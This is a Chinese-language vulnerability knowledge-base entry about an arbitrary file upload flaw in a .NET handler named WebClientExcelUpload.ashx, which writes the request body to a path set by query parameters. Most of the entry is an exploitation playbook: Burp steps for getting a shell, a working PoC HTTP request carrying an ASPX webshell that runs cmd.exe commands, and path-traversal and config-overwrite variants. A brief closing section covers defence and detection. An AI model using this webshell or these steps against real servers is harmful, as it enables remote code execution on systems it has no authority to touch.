---
id: web-dotnet-ashx-upload-query-filename-path-arbitrary-write
title: .NET IHttpHandler 上传用 GET fileName/filePath 直接 Server.MapPath 写文件：改后缀为 aspx 绕过前端白名单 getshell
type: scenario
domain: web
path: web/dotnet
technique: dotnet-ashx-query-filename-path-arbitrary-upload
aliases:
- ashx 任意文件上传
- WebClientExcelUpload
- fileName filePath 上传
- IHttpHandler 上传绕过
- Excel 导入 getshell
tags:
- dotnet
- aspnet
- ashx
- upload
- arbitrary-file-write
- webshell
- file-upload
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V837
  verified_at: '2026-11-16T00:26:30+08:00'
  notes: 已对照原文核对：前端文件框仅 *.xls;*.xlsx，WebClientExcelUpload.ashx 的 ProcessRequest 直接取 QueryString[fileName]/[filePath] 拼 Server.MapPath，Directory.CreateDirectory 后 FileMode.Create 把 Request.InputStream 原样写入，无任何过滤；原文改后缀为 aspx 成功 getshell。已修正 PoC：抓包显示 Content-Type 虽为 multipart/form-data，正文是纯 xls(PK) 字节，处理器不解析 multipart，故 PoC 改为原始 ASPX 正文并加注意说明。未验证点：未实际复现；目标目录可执行与权限需按环境确认。
---

## 一句话结论

上层应用只在前端文件选择框限制 `.xls/.xlsx`，后端 `WebClientExcelUpload.ashx` 的 `ProcessRequest` 却直接从 URL 查询串取 `fileName` 与 `filePath`，拼接后 `Server.MapPath` 并 `FileMode.Create` 写入请求体——把 Burp 里的 `fileName` 改为 `shell.aspx`、`filePath` 指向 Web 目录即可上传任意内容的 ASPX webshell，前端后缀限制形同虚设。

## 原理

- **前端限制不可信**：Excel 导入界面用文件选择框过滤 `*.xls;*.xlsx`，这只是浏览器/控件侧的提示，与后端接收逻辑无关。
- **后端取值**：`.ashx` 的 `IHttpHandler.ProcessRequest(HttpContext context)` 中 `fileNameStr = context.Request.QueryString["fileName"]; filePathStr = context.Request.QueryString["filePath"]; targetPath = context.Server.MapPath(filePathStr + fileNameStr);`，随后 `Directory.CreateDirectory` 并按 `FileMode.Create` 把 `context.Request.InputStream` 原样写入 `targetPath`。
- **没有任何校验**：文件名、路径、扩展名、内容均未过滤；`filePath` 可控意味着可写入 Web 根目录或任意可写目录，`fileName` 可控意味着可决定后缀为 `.aspx`/`.ashx`/`.config` 等。
- **为什么能 getshell**：ASP.NET 按扩展名映射处理程序，`.aspx` 文件被 IIS 交给 ASP.NET 编译执行，写入的请求体即 ASPX 代码；只要目标目录在 Web 应用内且 IIS 有执行权限，访问上传文件即执行。
- **隐蔽性**：文件名可控时也可写 `.config`/`.asax` 等进一步扩展；路径可控还能覆盖已有文件。

## 触发条件

- 目标存在类似 `WebClientExcelUpload.ashx` 的上传处理器：使用查询串或表单中的文件名/路径直接拼接落盘。
- 攻击者能访问该 `.ashx` 并发送 multipart POST（通常需要有效低权限会话/后台登录）。
- 目标 Web 目录可写且 IIS 对上传目录允许脚本执行（默认多数目录允许）。
- 前端允许选择 xls 但后端不校验后端内容。

## 利用步骤

1. 进入班级管理/数据导入，选择任意 `.xls` 上传，Burp 抓包。
2. 观察请求 `POST /WebClientExcelUpload.ashx?fileName=...&filePath=FileUpload/Temp/`；客户端虽带 `multipart/form-data` 头，抓包正文实际是 xls 的原始 `PK` 字节（不是 multipart 分段），处理器会把该 InputStream 原样落盘。
3. 将 `fileName` 改为 `shell.aspx`（URL 编码），`filePath` 改为 Web 可访问目录（如 `/`、`/FileUpload/`、`/upload/`）；请求正文整体替换为 ASPX webshell 字节（正文即落盘内容，不要再套 multipart 分段）。
4. Forward 发送，响应提示上传成功（或创建目录/写入成功）。
5. 访问 `http://target/<filePath>/shell.aspx?cmd=whoami` 验证执行；必要时调整路径/权限重试。

## PoC

```http
POST /WebClientExcelUpload.ashx?fileName=shell.aspx&filePath=FileUpload/Temp/&append=false HTTP/1.1
Content-Type: multipart/form-data

<%@ Page Language="C#" %><% Response.Write(System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"]).StandardOutput.ReadToEnd()); %>
```

> 注意：`ProcessRequest` 直接读取 `context.Request.InputStream` 逐块写入目标文件，不做 multipart 解析；正文必须就是希望落盘的 ASPX 内容（原文正常上传时正文也是纯 xls 字节）。

## 变体与关联

- **变体**：`fileName` 可用路径穿越（`../../shell.aspx`）覆盖其它目录；`filePath` 可写 `bin/` 配合预编译或 `.config` 提权。
- **变体**：同类处理器可能用 POST 表单字段或 Header 传递文件名/路径，审计时全局搜 `QueryString["fileName"]`、`Server.MapPath` + `FileMode.Create`/`SaveAs`。
- **关联**：[[web-dotnet-jhsoft-editmain-arbitrary-file-write]]、[[web-dotnet-tplus-upload-aspx-precompiled-dll-bin-rce]]、[[web-dotnet-smarterstats-grpc-serviceoperations-arbitrary-file-read-write-webshell-rce]]（.NET 任意写/上传 getshell 其它案例）。
- **边界**：目标目录禁止脚本执行、IIS 对 `.aspx` 做了请求过滤、或应用以低权限运行且目录不可写时失败；上传需有效会话/CSRF 校验时先获取。

## 检测与防御

- **防御**：后端用白名单校验扩展名与 MIME，生成随机文件名，固定保存目录并禁止脚本执行；不要信任客户端文件名；路径做规范化与根目录约束。
- **加固**：上传目录设置 `IIS` 处理程序拒绝 `.aspx/.ashx/.config`；应用最小权限；开启请求体大小限制与病毒扫描。
- **检测**：上传请求中 `fileName` 含 `.aspx/.ashx/.config` 或路径穿越；上传目录出现可执行脚本；访问上传目录的脚本文件；IIS 日志中 `.ashx` 请求带异常查询串。
